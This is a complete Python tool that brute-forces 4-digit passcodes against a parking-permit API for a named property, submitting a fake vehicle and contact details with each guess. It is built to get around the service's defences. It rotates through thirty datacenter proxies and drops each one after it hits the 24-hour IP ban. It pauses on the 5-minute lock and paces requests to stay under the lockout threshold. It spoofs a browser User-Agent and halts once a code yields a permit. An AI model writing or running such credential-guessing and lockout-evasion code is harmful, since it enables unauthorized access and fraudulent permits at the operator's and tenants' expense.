#!/usr/bin/env python3
"""Parking passcode checker for api.propertyboss.io.

Checks a range of 4-digit codes against the temporary-permit endpoint.

Features over the original script:
  - Classifies every response: MATCH / DENIED / LOCKED / RATE_LIMITED / UNEXPECTED / ERROR
  - Lock-aware: the 5-minute policy lock pauses all workers instead of burning
    codes; the 24-hour per-IP lock bans that proxy and moves on. Locked codes
    are retried after the lock clears (never marked as denied)
  - Global request pacing (MIN_REQUEST_INTERVAL) to stay under the lock threshold
  - Every request appended to attempts.jsonl with status, latency, headers, body
  - Checkpoint/resume: codes with a final verdict in attempts.jsonl are skipped
  - One console line per request; full header/body dump once per response shape
  - Live progress with counts, rate, ETA and lock state

Usage:
  .venv/bin/python probe_runner.py                     # normal run (resumes)
  .venv/bin/python probe_runner.py --fresh             # ignore checkpoint
  .venv/bin/python probe_runner.py --interval 3        # one request per 3s
  .venv/bin/python probe_runner.py --verbose           # dump every response
"""
import argparse
import json
import sys
import threading
import time
from collections import Counter
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime

import requests

# ================= Configuration Area =================
# Add your proxies here. Format: "http://ip:port" or "http://user:pass@ip:port"
# Leave empty to use your native connection.
PROXY_LIST = [
    # Oxylabs dedicated datacenter proxies
    "http://dc.oxylabs.io:8001",
    "http://dc.oxylabs.io:8002",
    "http://dc.oxylabs.io:8003",
    "http://dc.oxylabs.io:8004",
    "http://dc.oxylabs.io:8005",
    "http://dc.oxylabs.io:8006",
    "http://dc.oxylabs.io:8007",
    "http://dc.oxylabs.io:8008",
    "http://dc.oxylabs.io:8009",
    "http://dc.oxylabs.io:8010",
    "http://dc.oxylabs.io:8011",
    "http://dc.oxylabs.io:8012",
    "http://dc.oxylabs.io:8013",
    "http://dc.oxylabs.io:8014",
    "http://dc.oxylabs.io:8015",
    "http://dc.oxylabs.io:8016",
    "http://dc.oxylabs.io:8017",
    "http://dc.oxylabs.io:8018",
    "http://dc.oxylabs.io:8019",
    "http://dc.oxylabs.io:8020",
    "http://dc.oxylabs.io:8021",
    "http://dc.oxylabs.io:8022",
    "http://dc.oxylabs.io:8023",
    "http://dc.oxylabs.io:8024",
    "http://dc.oxylabs.io:8025",
    "http://dc.oxylabs.io:8026",
    "http://dc.oxylabs.io:8027",
    "http://dc.oxylabs.io:8028",
    "http://dc.oxylabs.io:8029",
    "http://dc.oxylabs.io:8030",
]
# Your target address configuration: each target contains Site ID and Policy ID
TARGETS = [
    {
        "name": "281 Lodestar",
        "site_id": "k564q1ekn15p9dyg0a57xrm178",
        "policy_id": "vrx2zeq3515h56pkzg02kjy9kc",
        "tenant": "281 Lodestar",
        "base_url": "https://levity.parkingattendant.com",
    },
    # You can add more targets below...
    # { "name": "Site_B", "site_id": "...", "policy_id": "...", "tenant": "..." }
]

URL = "https://api.propertyboss.io/v1/permits/temporary"

# Runtime settings (overridable via CLI flags)
DEFAULTS = {
    "workers": 10,
    "interval": 0.0,        # global minimum seconds between request starts (0 = off)
    "start": 5000,          # inclusive code range
    "end": 5100,            # inclusive
    "timeout": 10,
}
MAX_RETRIES = 5             # network / 5xx / 429 retries per code
LOCK_SECONDS = 300          # server-reported lock duration ("locked for 5 minutes")
LOCK_MARGIN = 15            # extra seconds of slack when pausing for a lock
LOCK_WAIT_ROUNDS = 30       # max lock-wait cycles per code before giving up
PROXY_DISABLE_AFTER = 2     # failures before a proxy is removed from the pool
ATTEMPTS_LOG = "attempts.jsonl"
FINAL_RESULTS = "final_results.json"

# ================= Shared state =================
GUARD = threading.Lock()            # protects everything below
LOCK_UNTIL = 0.0                    # monotonic deadline; now < LOCK_UNTIL means locked
NEXT_SLOT = 0.0                     # monotonic; global pacing scheduler
STOP = threading.Event()            # set on first success to halt the run
STATS = Counter()                   # outcome counters
PROXY_FAILURES = {}                 # proxy -> failure count
NEXT_PROXY = 0                      # round-robin index into PROXY_LIST
SEEN_SHAPES = set()                 # (status, body-prefix) already dumped in full
ATTEMPT_COUNT = 0                   # total requests made this run
FINAL_COUNT = 0                     # codes with a final verdict this run
START_MONO = time.monotonic()       # run start
_local = threading.local()          # per-thread requests.Session


def now_str():
    return datetime.now().strftime("%H:%M:%S")


def get_session():
    """One Session per thread: requests.Session is not thread-safe."""
    session = getattr(_local, "session", None)
    if session is None:
        session = requests.Session()
        session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "Content-Type": "application/json",
            "Accept": "application/json",
        })
        _local.session = session
    return session


def build_payload(target, code):
    return {
        "location": target["site_id"],
        "policy": target["policy_id"],
        "vehicle": "GAY876",
        "tenant": target.get("tenant", "384 Transport"),
        "token": code,
        "space": "GUEST/VISITOR",
        "duration": "PT24H",
        "notes": "BMW",
        "name": "Gay Park",
        "email": "iamgay@gmail.com",
        "tel": "9092849078",
    }


def classify(status, body):
    """Map an HTTP response to an outcome class."""
    if status in (200, 201):
        return "MATCH"
    if status == 429:
        return "RATE_LIMITED"
    if "locked" in body.lower():
        return "LOCKED"
    if status in (401, 403):
        return "DENIED"
    return "UNEXPECTED"


def lock_kind(body):
    """'ip' for the 24h per-IP lock, 'policy' for the 5-minute lock, else None."""
    low = body.lower()
    if "locked" not in low:
        return None
    return "ip" if "from this ip" in low else "policy"


def lock_seconds_from(headers):
    """Use Retry-After if the server sends it, otherwise the known 5 minutes."""
    retry_after = headers.get("Retry-After")
    if retry_after:
        try:
            return max(int(float(retry_after)), LOCK_SECONDS)
        except ValueError:
            pass
    return LOCK_SECONDS


def log_attempt(record):
    """Append one full request record to the attempts log (thread-safe)."""
    global ATTEMPT_COUNT
    with GUARD:
        ATTEMPT_COUNT += 1
        with open(ATTEMPTS_LOG, "a", encoding="utf-8") as fh:
            fh.write(json.dumps(record, ensure_ascii=False) + "\n")


def dump_shape_once(status, body, headers, code, outcome, verbose):
    """Print the full response once per distinct (status, body-prefix)."""
    shape = (status, body[:60])
    with GUARD:
        if shape in SEEN_SHAPES:
            return False
        SEEN_SHAPES.add(shape)
    if not verbose:
        print(f"[{now_str()}] First {outcome} response for code {code} (full dump; later ones are one line):")
        for key, value in headers.items():
            print(f"    {key}: {value}")
        print(f"    body: {body[:500]}")
    return True


def wait_if_locked():
    """Sleep until the policy lock is over. Shared by all workers."""
    while not STOP.is_set():
        with GUARD:
            remaining = LOCK_UNTIL - time.monotonic()
        if remaining <= 0:
            return
        time.sleep(min(remaining, 1.0))


def wait_for_slot(interval):
    """Global pacing: reserve one start slot, sleep until it. Across all workers
    at most one request starts per `interval` seconds."""
    global NEXT_SLOT
    if interval <= 0:
        return
    with GUARD:
        slot = max(time.monotonic(), NEXT_SLOT)
        NEXT_SLOT = slot + interval
    delay = slot - time.monotonic()
    if delay > 0:
        time.sleep(delay)


def pick_proxy():
    """Round-robin: every exit IP gets an even share of the failure budget."""
    if not PROXY_LIST:
        return None
    global NEXT_PROXY
    with GUARD:
        proxy = PROXY_LIST[NEXT_PROXY % len(PROXY_LIST)]
        NEXT_PROXY += 1
        return proxy


def handle_proxy_failure(proxy):
    if not proxy:
        return
    with GUARD:
        PROXY_FAILURES[proxy] = PROXY_FAILURES.get(proxy, 0) + 1
        if PROXY_FAILURES[proxy] >= PROXY_DISABLE_AFTER and proxy in PROXY_LIST:
            print(f"[{now_str()}] Proxy {proxy} failed {PROXY_FAILURES[proxy]}x. Disabling it.")
            PROXY_LIST.remove(proxy)


def ban_proxy(proxy):
    """Remove a proxy after its exit IP hits the 24-hour lock."""
    with GUARD:
        if proxy in PROXY_LIST:
            PROXY_LIST.remove(proxy)
            print(f"[{now_str()}] Banned {proxy} (24h IP lock). {len(PROXY_LIST)} proxies left.")


def validate_code(target, code, args):
    """Try one code. Returns a final verdict dict, or None if the run was stopped."""
    global LOCK_UNTIL
    payload = build_payload(target, code)
    net_retries = 0
    lock_rounds = 0

    while not STOP.is_set():
        wait_if_locked()
        if STOP.is_set():
            return None
        wait_for_slot(args.interval)

        proxy = pick_proxy()
        req_proxies = {"http": proxy, "https": proxy} if proxy else None
        started = time.monotonic()
        try:
            response = get_session().post(
                URL, data=payload, params=payload,
                timeout=args.timeout, proxies=req_proxies,
            )
        except requests.RequestException as exc:
            handle_proxy_failure(proxy)
            net_retries += 1
            log_attempt({
                "ts": now_str(), "target": target["name"], "code": code,
                "proxy": proxy, "outcome": "ERROR", "error": str(exc),
                "final": net_retries > MAX_RETRIES,
            })
            if net_retries > MAX_RETRIES:
                return {"target": target["name"], "code": code, "outcome": "ERROR",
                        "message": f"network: {exc}"}
            time.sleep(1)
            continue

        latency_ms = int((time.monotonic() - started) * 1000)
        body_text = response.text or ""
        outcome = classify(response.status_code, body_text)
        kind = lock_kind(body_text) if outcome == "LOCKED" else None

        if kind == "policy":
            seconds = lock_seconds_from(response.headers)
            with GUARD:
                LOCK_UNTIL = max(LOCK_UNTIL, time.monotonic() + seconds + LOCK_MARGIN)
            deadline = datetime.now().timestamp() + (LOCK_UNTIL - time.monotonic())
            print(f"[{now_str()}] Policy locked for {seconds}s. Pausing all workers until "
                  f"{datetime.fromtimestamp(deadline).strftime('%H:%M:%S')} (code {code} will be retried).")
        elif kind == "ip" and proxy is not None:
            ban_proxy(proxy)
            print(f"[{now_str()}] Code {code}: 24h IP lock via {proxy}. Retrying on another proxy.")
        elif kind == "ip":
            # IP lock but no proxy left to swap to: back off briefly and retry.
            with GUARD:
                LOCK_UNTIL = max(LOCK_UNTIL, time.monotonic() + 60)

        final = outcome in ("MATCH", "DENIED")
        log_attempt({
            "ts": now_str(), "target": target["name"], "code": code,
            "proxy": proxy, "status": response.status_code, "outcome": outcome,
            "lock_kind": kind, "latency_ms": latency_ms, "attempt_no": net_retries + 1,
            "headers": dict(response.headers), "body": body_text[:1000],
            "final": final,
        })
        dump_shape_once(response.status_code, response.text or "", response.headers,
                        code, outcome, args.verbose)

        if final:
            return {"target": target["name"], "code": code, "outcome": outcome,
                    "status": response.status_code,
                    "message": "Matched!" if outcome == "MATCH" else "Invalid passcode"}

        if outcome == "RATE_LIMITED":
            net_retries += 1
            if net_retries > MAX_RETRIES:
                return {"target": target["name"], "code": code, "outcome": "ERROR",
                        "message": "rate limited, retries exhausted"}
            time.sleep(5 * net_retries)
            continue

        if outcome == "UNEXPECTED":
            net_retries += 1
            if net_retries > MAX_RETRIES:
                return {"target": target["name"], "code": code, "outcome": "ERROR",
                        "message": f"unexpected {response.status_code}, retries exhausted"}
            time.sleep(1)
            continue

        # Policy lock: the loop top sleeps until it clears, then retries this code.
        # IP lock with a banned proxy: the loop top retries on the next proxy at once.
        lock_rounds += 1
        if lock_rounds > LOCK_WAIT_ROUNDS:
            return {"target": target["name"], "code": code, "outcome": "ERROR",
                    "message": f"still locked after {lock_rounds} wait rounds"}

    return None


def load_checkpoint():
    """Codes that already have a final verdict in the attempts log."""
    done = set()
    match_code = None
    try:
        with open(ATTEMPTS_LOG, "r", encoding="utf-8") as fh:
            for line in fh:
                try:
                    rec = json.loads(line)
                except json.JSONDecodeError:
                    continue
                if rec.get("final"):
                    done.add((rec.get("target"), rec.get("code")))
                    if rec.get("outcome") == "MATCH":
                        match_code = rec.get("code")
    except FileNotFoundError:
        pass
    return done, match_code


def run_probe_sweep(targets, codes, args):
    global FINAL_COUNT, START_MONO

    done, match_code = (set(), None)
    if not args.fresh:
        done, match_code = load_checkpoint()

    if match_code:
        print(f"Checkpoint already contains a MATCH for code {match_code}. Nothing to do.")
        return

    tasks = [(t, c) for t in targets for c in codes
             if (t["name"], c) not in done]
    skipped = len(targets) * len(codes) - len(tasks)
    if skipped:
        print(f"Resuming: skipping {skipped} codes with a final verdict in {ATTEMPTS_LOG}. "
              f"({len(tasks)} left.) Use --fresh to re-check everything.")

    print(f"Starting run: {len(targets)} target(s), {len(tasks)} code(s) to check, "
          f"{args.workers} workers, pacing {args.interval}s between requests.")
    START_MONO = time.monotonic()

    with ThreadPoolExecutor(max_workers=args.workers) as executor:
        future_to_task = {executor.submit(validate_code, t, c, args): (t, c)
                          for t, c in tasks}
        for future in as_completed(future_to_task):
            if future.cancelled():
                continue
            try:
                result = future.result()
            except Exception as exc:  # collector must never die
                result = {"target": "?", "code": "?", "outcome": "ERROR",
                          "message": f"collector crash: {exc}"}
            if result is None:
                continue

            with GUARD:
                STATS[result["outcome"]] += 1
                FINAL_COUNT += 1
                count = FINAL_COUNT
                if result["outcome"] == "MATCH":
                    STOP.set()
                    executor.shutdown(wait=False, cancel_futures=True)

            if result["outcome"] == "MATCH":
                print(f"\n{'=' * 60}")
                print(f"  SUCCESS  Target: {result['target']}  Code: {result['code']}")
                print(f"{'=' * 60}\n")
                break

            icon = {"DENIED": "x", "ERROR": "!", "UNEXPECTED": "?",
                    "LOCKED": "L", "RATE_LIMITED": "~"}[result["outcome"]]
            print(f"[{now_str()}] {icon} {result['code']} {result['outcome']} "
                  f"({result.get('status', '-')}) {result['message']}")

            if count % 10 == 0:
                elapsed = time.monotonic() - START_MONO
                rate = count / elapsed * 60 if elapsed > 0 else 0
                remaining = len(tasks) - count
                eta_min = (remaining / rate) if rate > 0 else float("inf")
                with GUARD:
                    lock_left = max(0, LOCK_UNTIL - time.monotonic())
                lock_note = f" | lock: {lock_left:.0f}s left" if lock_left > 0 else ""
                print(f"--- Progress: {count}/{len(tasks)} | {dict(STATS)} | "
                      f"{rate:.1f} codes/min | ETA {eta_min:.1f} min{lock_note} ---")

    elapsed = time.monotonic() - START_MONO
    print(f"\nDone in {elapsed:.1f}s. Final stats: {dict(STATS)}")
    with GUARD:
        summary = {
            "finished_at": datetime.now().isoformat(timespec="seconds"),
            "elapsed_seconds": round(elapsed, 1),
            "stats": dict(STATS),
            "attempts_logged": ATTEMPT_COUNT,
        }
    with open(FINAL_RESULTS, "w", encoding="utf-8") as fh:
        json.dump(summary, fh, indent=2)
    print(f"Summary written to {FINAL_RESULTS}. Full request log: {ATTEMPTS_LOG}.")


def parse_args():
    parser = argparse.ArgumentParser(description="Internal parking passcode sweep (propertyboss.io)")
    parser.add_argument("--workers", type=int, default=DEFAULTS["workers"])
    parser.add_argument("--interval", type=float, default=DEFAULTS["interval"],
                        help="global minimum seconds between request starts")
    parser.add_argument("--start", type=int, default=DEFAULTS["start"], help="first code (inclusive)")
    parser.add_argument("--end", type=int, default=DEFAULTS["end"], help="last code (inclusive)")
    parser.add_argument("--timeout", type=float, default=DEFAULTS["timeout"])
    parser.add_argument("--verbose", action="store_true", help="dump every response in full")
    parser.add_argument("--fresh", action="store_true", help="ignore the checkpoint and re-check all codes")
    parser.add_argument("--no-proxy", action="store_true", help="use the direct connection only")
    return parser.parse_args()


if __name__ == "__main__":
    args = parse_args()
    if args.no_proxy:
        PROXY_LIST.clear()
    if args.end < args.start:
        sys.exit("--end must be >= --start")
    codes = [f"{i:04d}" for i in range(args.start, args.end + 1)]
    run_probe_sweep(targets=TARGETS, codes=codes, args=args)
